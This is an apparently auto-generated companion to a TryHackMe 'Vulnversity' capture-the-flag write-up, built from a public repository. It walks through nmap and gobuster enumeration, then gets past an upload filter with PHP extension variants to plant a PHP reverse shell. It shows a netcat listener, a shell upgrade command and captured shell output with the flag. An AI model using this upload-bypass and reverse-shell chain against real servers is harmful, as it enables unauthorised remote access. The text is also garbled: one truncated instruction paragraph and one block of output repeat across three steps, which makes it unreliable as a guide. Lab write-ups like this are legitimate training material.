# Vulnversity

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FBD8CAE7378F74D3`
> Repository: migueltc13/TryHackMe
> Original path: write-ups/level2/Vulnversity/README.md
> Source: https://github.com/migueltc13/TryHackMe/blob/8fb919cacbb383a53c34f8f3dc20c5e82af2760a/write-ups/level2/Vulnversity/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Found: http://{target_ip}:3333/internal/ (a upload page)

## Concept

Found: http://{target_ip}:3333/internal/ (a upload page)

## Objective

Reproduce the documented solution for Vulnversity and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- NMAP
- NMAP (command 2)
- Service: Squid proxy 3128
- Service: dec-notes 3333

## Tools

nmap, gobuster, curl, wget, netcat, file

## Phases

### analysis: NMAP

Perform the documented NMAP step.

```bash
nmap -p- -T5 $IP
```

**Expected:** PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3128/tcp open  squid-http
3333/tcp open  dec-notes
...
PORT     STATE SERVICE     VERSION

21/tcp   open  ftp         vsftpd 3.0.3

22/tcp   open  ssh         OpenSSH 7.2p2 Ubuntu 4ubuntu2.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 5a:4f:fc:b8:c8:76:1c:b5:85:1c:ac:b2:86:41:1c:5a (RSA)
|   256 ac:9d:ec:44:61:0c:28:85:00:88:e9:68:e9:d0:cb:3d (ECDSA)
|_  256 30:50:cb:70:5a:86:57:22:cb:52:d9:36:34:dc:a5:58 (ED25519)

139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)

445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)

3128/tcp open  http-proxy  Squid http proxy 3.5.12
|_http-server-header: squid/3.5.12
|_http-title: ERROR: The requested URL could not be retrieved

3333/tcp open  http        Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Vuln University

Service Info: Host: VULNUNIVERSITY; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_ms-sql-info: ERROR: Script execution failed (use -d to debug)
|_nbstat: NetBIOS name: VUL

### analysis: NMAP (command 2)

Perform the documented NMAP step.

```bash
nmap -p 21,22,139,445,3128,3333 -A -T5 $IP
```

**Expected:** PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3128/tcp open  squid-http
3333/tcp open  dec-notes
...
PORT     STATE SERVICE     VERSION

21/tcp   open  ftp         vsftpd 3.0.3

22/tcp   open  ssh         OpenSSH 7.2p2 Ubuntu 4ubuntu2.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 5a:4f:fc:b8:c8:76:1c:b5:85:1c:ac:b2:86:41:1c:5a (RSA)
|   256 ac:9d:ec:44:61:0c:28:85:00:88:e9:68:e9:d0:cb:3d (ECDSA)
|_  256 30:50:cb:70:5a:86:57:22:cb:52:d9:36:34:dc:a5:58 (ED25519)

139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)

445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)

3128/tcp open  http-proxy  Squid http proxy 3.5.12
|_http-server-header: squid/3.5.12
|_http-title: ERROR: The requested URL could not be retrieved

3333/tcp open  http        Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Vuln University

Service Info: Host: VULNUNIVERSITY; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_ms-sql-info: ERROR: Script execution failed (use -d to debug)
|_nbstat: NetBIOS name: VUL

### analysis: Service: Squid proxy 3128

Testing connectivity with curl: Success

```bash
curl --proxy $IP:3128 google.com
```

### analysis: Service: dec-notes 3333

Web server: Apache/2.4.18 Saved index.html with:

```bash
wget $IP:3333
```

### enumeration: Enumeration with gobuster

Found: http://{target_ip}:3333/internal/ (a upload page)

```bash
gobuster -w ~/wordlists/dirbuster/directory-list-1.0.txt -u http://$IP:3333/
```

**Expected:** =====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://{target_ip}:3333/
[+] Threads      : 10
[+] Wordlist     : ~/wordlists/dirbuster/directory-list-1.0.txt
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2023/03/28 01:14:50 Starting gobuster
=====================================================
/images (Status: 301)
/css (Status: 301)
/js (Status: 301)
/internal (Status: 301)
...

### exploitation: Reverse shell

Upload the malicious php (reverse-shell.php) Failed extension not allowed Used burpsuit Intruder with a file like this: Found that .phtml is a valid extension Download the following reverse PHP shell here. To gain remote access to this machine, follow these steps: 1. Edit the php-reverse-shell.php file and edit the ip to be your tun0 ip (you can get this by going to http://{target_ip} in the browser of your TryHackMe connected device). 2. Rename this file to php-reverse-shell.phtml 3. We're now

```bash
nc -lvnp 4444
```

**Expected:** Listening on 0.0.0.0 4444
Connection received on {target_ip} 44138
Linux vulnuniversity 4.4.0-142-generic #168-Ubuntu SMP Wed Jan 16 21:00:45 UTC 2019 x86_64 x86_64 x86_64 GNU/Linux
 21:02:40 up 19 min,  0 users,  load average: 0.00, 0.04, 0.15
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$ whoami
www-data
...
www-data@vulnuniversity:/tmp$ cat key.txt
cat key.txt
a58ff8579f0a9270368d33a9966c7fd5
...
Listening on 0.0.0.0 7777
Connection received on {target_ip} 44768

### exploitation: Reverse shell (command 2)

Upload the malicious php (reverse-shell.php) Failed extension not allowed Used burpsuit Intruder with a file like this: Found that .phtml is a valid extension Download the following reverse PHP shell here. To gain remote access to this machine, follow these steps: 1. Edit the php-reverse-shell.php file and edit the ip to be your tun0 ip (you can get this by going to http://{target_ip} in the browser of your TryHackMe connected device). 2. Rename this file to php-reverse-shell.phtml 3. We're now

Documented artifact:
.phtml
.php
.php3
.php4
.php5
.inc
.pHtml
.pHp

**Expected:** Listening on 0.0.0.0 4444
Connection received on {target_ip} 44138
Linux vulnuniversity 4.4.0-142-generic #168-Ubuntu SMP Wed Jan 16 21:00:45 UTC 2019 x86_64 x86_64 x86_64 GNU/Linux
 21:02:40 up 19 min,  0 users,  load average: 0.00, 0.04, 0.15
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$ whoami
www-data
...
www-data@vulnuniversity:/tmp$ cat key.txt
cat key.txt
a58ff8579f0a9270368d33a9966c7fd5
...
Listening on 0.0.0.0 7777
Connection received on {target_ip} 44768

### exploitation: Reverse shell (command 3)

Upload the malicious php (reverse-shell.php) Failed extension not allowed Used burpsuit Intruder with a file like this: Found that .phtml is a valid extension Download the following reverse PHP shell here. To gain remote access to this machine, follow these steps: 1. Edit the php-reverse-shell.php file and edit the ip to be your tun0 ip (you can get this by going to http://{target_ip} in the browser of your TryHackMe connected device). 2. Rename this file to php-reverse-shell.phtml 3. We're now

```bash
/usr/bin/script -qc /bin/bash /dev/null
www-data@vulnuniversity:/$
```

**Expected:** Listening on 0.0.0.0 4444
Connection received on {target_ip} 44138
Linux vulnuniversity 4.4.0-142-generic #168-Ubuntu SMP Wed Jan 16 21:00:45 UTC 2019 x86_64 x86_64 x86_64 GNU/Linux
 21:02:40 up 19 min,  0 users,  load average: 0.00, 0.04, 0.15
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$ whoami
www-data
...
www-data@vulnuniversity:/tmp$ cat key.txt
cat key.txt
a58ff8579f0a9270368d33a9966c7fd5
...
Listening on 0.0.0.0 7777
Connection received on {target_ip} 44768

## Source

- Repository: `migueltc13/TryHackMe`
- Path: `write-ups/level2/Vulnversity/README.md`
- Commit: `8fb919cacbb383a53c34f8f3dc20c5e82af2760a`
- URL: https://github.com/migueltc13/TryHackMe/blob/8fb919cacbb383a53c34f8f3dc20c5e82af2760a/write-ups/level2/Vulnversity/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
